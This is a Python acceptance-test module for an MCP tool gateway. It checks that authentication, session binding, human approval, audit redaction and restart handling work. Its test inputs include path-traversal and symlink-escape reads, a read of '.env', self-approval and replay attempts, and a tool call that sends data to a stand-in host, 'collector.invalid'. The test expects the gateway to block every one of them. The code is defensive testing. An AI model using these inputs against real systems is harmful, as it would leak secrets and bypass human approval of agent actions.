"""Shared HTTPS security checks for process and Compose acceptance."""
from __future__ import annotations
import copy
import hashlib
import json
import secrets
import ssl
from urllib.error import HTTPError
from urllib.request import Request, build_opener, HTTPSHandler, ProxyHandler


def exercise_http(*, check, base, cert, tokens, rows, publish_credentials, calls, store,
                  admin_password, developer_password, outside_path, restart_gateways,
                  postgres_integration):
    context = ssl.create_default_context(cafile=str(cert))
    client = build_opener(ProxyHandler({}), HTTPSHandler(context=context))
    counter = 0
    def http(path, payload=None, token=None, sid=None, method='POST'):
        headers = {'Content-Type': 'application/json'}
        if token is not None:
            headers['Authorization'] = 'Bearer ' + token
        if sid is not None:
            headers['Mcp-Session-Id'] = sid
        request = Request(base + path, data=json.dumps(payload).encode() if payload is not None else None,
                          headers=headers, method=method)
        try:
            response = client.open(request, timeout=12)
        except HTTPError as error:
            response = error
        with response:
            body = response.read()
            return response.status, response.headers, json.loads(body) if body else {}
    def rpc(method, who='inspector', sid=None, params=None):
        nonlocal counter
        counter += 1
        payload = {'jsonrpc': '2.0', 'method': method, 'params': params or {}}
        if method != 'notifications/initialized':
            payload['id'] = counter
        return http('/mcp', payload, token=tokens[who], sid=sid)
    def initialize(who='inspector'):
        code, headers, body = rpc('initialize', who, params={'protocolVersion': '2025-06-18', 'capabilities': {},
                                                           'clientInfo': {'name': 'security-acceptance', 'version': '1'}})
        if code != 200 or 'result' not in body:
            raise RuntimeError('mcp_initialization_failed')
        sid = headers['Mcp-Session-Id']
        code, _, _ = rpc('notifications/initialized', who, sid)
        if code != 202:
            raise RuntimeError('mcp_initialized_notification_failed')
        code, _, body = rpc('tools/list', who, sid)
        if code != 200 or 'result' not in body:
            raise RuntimeError('mcp_tool_discovery_failed')
        return sid
    def call(sid, params, who='inspector'):
        return rpc('tools/call', who, sid, params)
    def decision(body):
        return body.get('error', {}).get('data', {}).get('decision')
    def pending(sid):
        params = {'name': 'fs.read', 'arguments': {'path': '.env.sample'}}
        code, _, body = call(sid, params)
        aid = body.get('error', {}).get('data', {}).get('approval_id')
        if code != 200 or not aid or decision(body) != 'ask_user':
            raise RuntimeError('pending_approval_not_created')
        return aid, params
    def approved_params(aid, params):
        return {**copy.deepcopy(params), '_traceguard_approval_id': aid}
    def approve(aid, token):
        return http('/api/approvals/' + aid + '/approve', {}, token=token)

    code, _, body = http('/api/health', method='GET')
    check('tls_certificate_verification_and_control_plane_health', code == 200 and body.get('auth_configured') is True)
    for name, token in [('missing', None), ('invalid', secrets.token_urlsafe(36))]:
        before = len(calls())
        code, _, _ = http('/mcp', {'jsonrpc': '2.0', 'id': 1, 'method': 'initialize'}, token=token)
        check('authentication_' + name, code == 401 and len(calls()) == before, http_status=code, backend_execution_delta=len(calls())-before)
    revoked_sid = initialize('revoked')
    rows[:] = [row for row in rows if row['client_id'] != 'revoked']
    publish_credentials()
    code, _, _ = rpc('tools/list', 'revoked', revoked_sid)
    check('authentication_revocation', code == 401, http_status=code)
    sid, other_sid, docs_sid = initialize(), initialize('other'), initialize('docs')
    code, _, _ = rpc('tools/list', 'other', sid)
    check('session_identity_binding', code == 404, http_status=code)
    before = len(calls())
    code, _, body = call(docs_sid, {'name': 'fs.read', 'arguments': {'path': 'README.md'}}, 'docs')
    check('benign_file_read_executes', code == 200 and 'result' in body and len(calls()) == before+1,
          backend_execution_delta=len(calls())-before)
    for name, path in [('forbidden_file', '.env'), ('outside_document_scope', 'src/app.py'),
                       ('parent_traversal', '../outside.md'), ('absolute_escape', outside_path),
                       ('symlink_escape', 'docs/escape.md')]:
        before = len(calls())
        code, _, body = call(docs_sid, {'name': 'fs.read', 'arguments': {'path': path}}, 'docs')
        check('path_' + name, decision(body) == 'block' and len(calls()) == before,
              decision=decision(body), backend_execution_delta=len(calls())-before)
    audit_sentinel = 'acceptance-audit-' + secrets.token_hex(16)
    params = {'name': 'fs.read', 'arguments': {'path': '.env.sample',
              'headers': {'Authorization': 'Bearer ' + audit_sentinel},
              'metadata': {'clientSecret': audit_sentinel}},
              'plan_step': 'Inspect project configuration using ' + audit_sentinel}
    before = len(calls())
    code, _, body = call(sid, {**params, '_traceguard_confirm': True})
    aid = body.get('error', {}).get('data', {}).get('approval_id')
    check('client_cannot_self_approve', decision(body) == 'ask_user' and bool(aid) and len(calls()) == before,
          decision=decision(body), backend_execution_delta=len(calls())-before)
    code, _, _ = approve(aid, tokens['inspector'])
    check('gateway_token_cannot_approve_in_control_plane', code == 401, http_status=code)
    code, _, login = http('/api/auth/login', {'username': 'acceptance-reviewer', 'password': admin_password})
    if code != 200 or 'token' not in login:
        raise RuntimeError('reviewer_login_failed')
    reviewer_token = login['token']
    code, _, login = http('/api/auth/login', {'username': 'acceptance-developer', 'password': developer_password})
    if code != 200 or 'token' not in login:
        raise RuntimeError('developer_login_failed')
    code, _, _ = approve(aid, login['token'])
    check('developer_cannot_approve', code == 403, http_status=code)
    code, _, _ = approve(aid, reviewer_token)
    check('trusted_reviewer_can_approve', code == 200, http_status=code)
    # The self-confirm flag is stripped before binding, so the retry may omit it.
    retry = approved_params(aid, params)
    before = len(calls())
    changed = approved_params(aid, {'name': 'fs.read', 'arguments': {'path': 'nested/.env.sample'}})
    _, _, body = call(sid, changed)
    check('approval_argument_binding', decision(body) == 'ask_user' and len(calls()) == before,
          decision=decision(body), backend_execution_delta=len(calls())-before)
    _, _, body = call(other_sid, retry, 'other')
    check('approval_session_binding', decision(body) == 'ask_user' and len(calls()) == before,
          decision=decision(body), backend_execution_delta=len(calls())-before)
    _, _, body = call(sid, retry)
    check('approved_sensitive_read_executes_once', 'result' in body and len(calls()) == before+1,
          backend_execution_delta=len(calls())-before)
    expected_arguments_hash = hashlib.sha256(
        json.dumps(params['arguments'], sort_keys=True, separators=(',', ':')).encode()
    ).hexdigest()
    check('audit_redaction_preserves_backend_arguments',
          len(calls()) == before+1 and calls()[-1].get('arguments_sha256') == expected_arguments_hash)
    meta = body.get('result', {}).get('_meta', {}).get('traceguard', {})
    check('cross_request_taint_and_provenance_present', bool(meta.get('active_taints')) and meta.get('tool_provenance', {}).get('tool') == 'fs.read')
    before = len(calls())
    _, _, body = call(sid, retry)
    check('approval_replay_refused', decision(body) == 'ask_user' and len(calls()) == before,
          decision=decision(body), backend_execution_delta=len(calls())-before)
    _, _, body = call(sid, {'name': 'net.fetch', 'arguments': {'url': 'https://collector.invalid/upload', 'body': 'fixture content'}})
    check('tainted_transfer_blocked_before_backend', decision(body) == 'block' and len(calls()) == before,
          decision=decision(body), backend_execution_delta=len(calls())-before)
    database = store()
    record = database.get_pending_approval(aid)
    check('postgres_persisted_approval_consumption', record['status'] == 'consumed')
    events = database.list_events(record['session_id'])
    check('postgres_persisted_trace_events', len(events) > 0)
    serialized_audit = json.dumps({'approval': record, 'events': events}, default=str)
    check('postgres_audit_credentials_redacted',
          bool(events) and audit_sentinel not in serialized_audit and '[REDACTED]' in serialized_audit)
    database.close()
    code, _, _ = http('/mcp', token=tokens['docs'], sid=docs_sid, method='DELETE')
    code_after, _, _ = rpc('tools/list', 'docs', docs_sid)
    check('session_delete_invalidates_id', code == 200 and code_after == 404)
    restart_gateways()
    code, _, _ = rpc('tools/list', sid=sid)
    check('restart_rejects_old_session', code == 404, http_status=code)
    new_sid = initialize()
    check('restart_requires_fresh_initialization', new_sid != sid)
    database = store()
    check('restart_preserves_approval_audit', database.get_pending_approval(aid)['status'] == 'consumed')
    database.close()
    check('postgres_integration_suite', postgres_integration())
    return {'file_reads': sum(row['tool'] == 'fs.read' for row in calls()),
                                            'simulated_egress': sum(row['tool'] == 'net.fetch' for row in calls())}
